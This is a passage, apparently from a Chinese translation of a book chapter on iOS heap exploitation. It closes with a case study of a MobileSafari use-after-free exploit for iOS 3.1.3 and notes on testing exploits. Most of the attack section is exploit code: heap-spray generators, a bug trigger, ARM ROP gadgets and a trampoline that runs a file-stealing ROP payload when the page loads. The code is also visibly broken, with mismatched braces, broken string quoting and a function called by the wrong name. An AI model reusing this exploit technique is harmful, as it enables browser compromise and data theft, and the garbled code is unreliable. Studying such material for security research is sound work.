
指定字符串的内容。它将被一些特定于漏洞利用的数据填充，其余部分将填充任意值（0xcccc）。

该漏洞本身是由属性对象在属性被释放时未从 Node 缓存中正确删除引起的。pwm() 函数的其余部分负责分配若干属性对象，并在分配后立即将其删除。

此时，漏洞利用通过调用 nodeSpray() 函数触发垃圾回收器，该函数由 genNodeSpray() 在开始时生成。除了触发垃圾回收器（从而确保属性由分配器释放）之外，它还将属性替换为正确大小的字符串。

最后一步是用需要执行的 shellcode 喷射堆，并触发对虚函数的调用（在此例中为 focus()）。这样，用于替换对象的字符串的前四个字节将充当虚表指针，并将执行重定向到攻击者控制的位置。

```
<html>
<body onload="pwm()">
<script>
function genNodeSpray3GS (len, count, addy1, addy2, reti, ret2, c,
objname) {
var evalstr = "function nodeSpray() { for(var i = 0; i < " + count + "; i++) { ";
evalstr += objname + "[" + i + "] = ' String.fromCharCode(";
var slide = 0x0c;
for (var i = 0; i < len; i++) {
if (i == 0 ) {
evalstr += addy1;
} else if (i == 1 || i == 17) {
evalstr += addy2;
evalstr += addy1 + slide;
} else if (i == 18) {
evalstr += ret2;
} else if (i == 19) {
evalstr += reti;
} else if (i > 1 && i < 4) {
evalstr += c;
} else {
evalstr += 0;
}
}
if (i != len-1) {
evalstr += ",";
}
}
}
evalstr += ');');
return evalstr;
}
```

```
function genNodeSpray (len, count, addy1, addy2, c, obname) {
 var evalstr = "function nodeSpray() { for (var i = 0; i < count; i++) { ";
 evalstr += obname + "[" + i + "] = ' String.fromCharCode(";
 for (var i = 0; i < len; i++) {
 if (i == 0) {
 evalstr += addy1;
 } else if (i == 1) {
 evalstr += addy2;
 } else if (i > 1 && i < 4) {
 evalstr += c;
 } else {
 evalstr += 0;
 }
 if (i == len-1) {
 evalstr += "',";
 }
 }
 evalstr += "); }";
 return evalstr;
}
```

```
function pwn(){
 var obj = new Array(40000);
 var attrs = new Array(100);
 // Safari 4.0.5 (64 bit, both DEBUG & RELEASE) 74 bytes -> 37 Uchars
 // Safari 4.0.5 (32 bit, both DEBUG & RELEASE) 40 bytes -> 20 Uchars
 // MobileSafari/iPhone 3.1.3 40 bytes -> 20 Uchars
 // Xaic1000 -> 0 open pages
 // hxxpd0000 -> 1 open page
 // 3g 0x5000000
 //eval(genNodeSpray(20, 8000, 0x0000, 0x05000, 52428, "obj"));
 eval(genNodeSpray3GS
 (20, 4000, 0x0000, 0x06000, 0x328c, 0x23ef, 52428, "obj"));
 // iOS 3.1.3 (20/3G):
 // gadget to gain control of SP, located at 0x33bdc92 (libSystem)
 //
```

```
// 33b4dc92 4698 mov sp, r3
// 33b4dc94 bfic pop {r2, r3, r4}
// 33b4dc96 4690 mov r8, r2
// 33b4dc98 469a mov sl, r3
// 33b4dc9a 46a3 mov fp, r4
// 33b4dc9c bdf0 pop {r4, r5, r6, r7, pc}
```

```
// note that we need to use jmpaddr+1 to enter thumb mode
// [for iOS 3.0 (2G/3G) use gadget at 0x31d8efb4]
//
//
// iOS 3.1.3 GS3:
```

因此我们分两阶段进行：

```
// 3299d162 6a07 ldr r7, [r0, #32]
// 3299d164 f8d00d28 ldr.w sp, [r0, #40]
// 3299d168 6a40 ldr r0, [r0, #36]
// 3299d16a 4700 bx r0
//
// r0 is a pointer to the crafted node. We point r7 to our crafted stack,
// and r0 to 0x328c23ee.
```

由于节点长度为 40 字节，栈指针指向我们无法控制的内容。

```
// 328c23ee f1a7d000 sub.w sp, r7, #0 ; 0x0
// 328c23f2 bd80 pop {r7, pc}
//
```

```
// iOS 3
var trampoline = "*123456789012" + encode_uint32(0x3298d163);
//var ropshellcode = vibrate_rop_3_1_3gs();
//we have to skip the first 28 bytes
var ropshellcode = stealFile_rop_3_1_3gs(0x600001c);
```

```
// 30
var trampoline = "*123456789012" + encode_uint32(0x33b4dc93);
//var ropshellcode = vibrate_rop_3_1_3g();
```

```
for(var i = 0; i < attrs.length; i++) {
    attrs[i] = document.createAttribute("PWN");
    attrs[i].nodeValue = 0;
}
```

```
// dangling pointers are us.
for(var i = 0; i < attrs.length; i++) {
    // bug trigger (used repeatedly to increase reliability)
    attrs[i].removeChild(attrs[i].childNodes[0]);
}
```

```
nodeSpray();

// no pages open: we can spray 10000 strings w/o SIGKILL
// 1 page open: we can only spray 8000 strings w/o SIGKILL
var retaddrs = new Array(20000);

for(var i = 0; i < retaddrs.length; i++) {
    retaddrs[i] = trampoline + ropshellcode;
}

// use after free on WebCore::Node object
// overwritten vtable pointer gives us control over PC
attrs[50].childNodes[0].focus();
}
</script>
</body>
</html>
```

## 测试基础设施

在开发漏洞利用程序时，确定使用哪种最合适的测试基础设施会出现许多困难。

测试漏洞利用程序时需要考虑多个因素。首先，用于测试的应用程序版本需要与漏洞利用程序预期运行的版本相同或尽可能接近。测试平台上运行的分配器需要尽可能接近真实分配器。最后，必须有一种简单的方法来多次测试漏洞利用程序。

一般来说，在开发过程中，最好准备好像用于源代码的 diff 或用于二进制文件的 BinDiff 这样的工具，以便探索真实系统与测试系统之间的差异。

与本章中你所见到的流程类似（其中大多数测试是在 Mac OS X 上进行的），通常可以使用运行 Mac OS X 的虚拟机或计算机来开始开发。事实上，通过比较源代码或二进制文件，可以识别测试环境和部署环境之间的共同特征。

通常，可以使用两种策略来测试漏洞利用程序。第一种策略是先在 32 位 Mac OS X 上开发它（如果涉及系统堆，则在虚拟机中），然后将其移植到越狱的 iPhone，最后在未越狱的 iPhone 上进行测试。使用此方法可以绕过在未越狱的 iPhone 上没有调试器可用的问题。

第二种策略仅在漏洞可以在测试程序中复制时才适用。也就是说，可以将易受攻击的库或框架包含在测试应用程序中，部署到开发者 iPhone 上，并从测试应用程序模拟触发条件。这种策略很少适用，但当适用时，它允许你使用 iPhone 应用程序的 Xcode 调试功能直接在手机上调试漏洞利用程序。

最后，绝对不能对测试环境中漏洞利用程序的功能做任何假设。事实上，iPhone 上的应用程序以一种可能与 Mac OS X 不同的方式进行沙箱隔离。此外，越狱 iPhone 会严重改变手机的底层安全基础设施，因此最好单独测试打算与漏洞利用程序一起运行的有效载荷。在第 8 章中，你将看到一些关于如何进行此类测试的想法。

## 摘要

本章探讨了 iOS 上两种最常用分配器的内部机制。它使用 Mac OS X 作为测试平台，完成了开发漏洞利用过程中大部分繁重的工作。

本文解释了控制 TCMalloc 和系统堆的若干技术。具体来说，本章致力于根据技术最适合的漏洞类型对技术进行分类。你了解了在较新版本的 iPhone 固件上开发漏洞利用所面临的挑战，特别是由于 ASLR 而导致创建可靠且可移植漏洞利用的问题。

最后，你了解了一个针对 iOS 3.1.3 的 MobileSafari 漏洞利用的真实案例，并学习了如何精确测试漏洞利用，而不会遇到移植问题和错误假设。
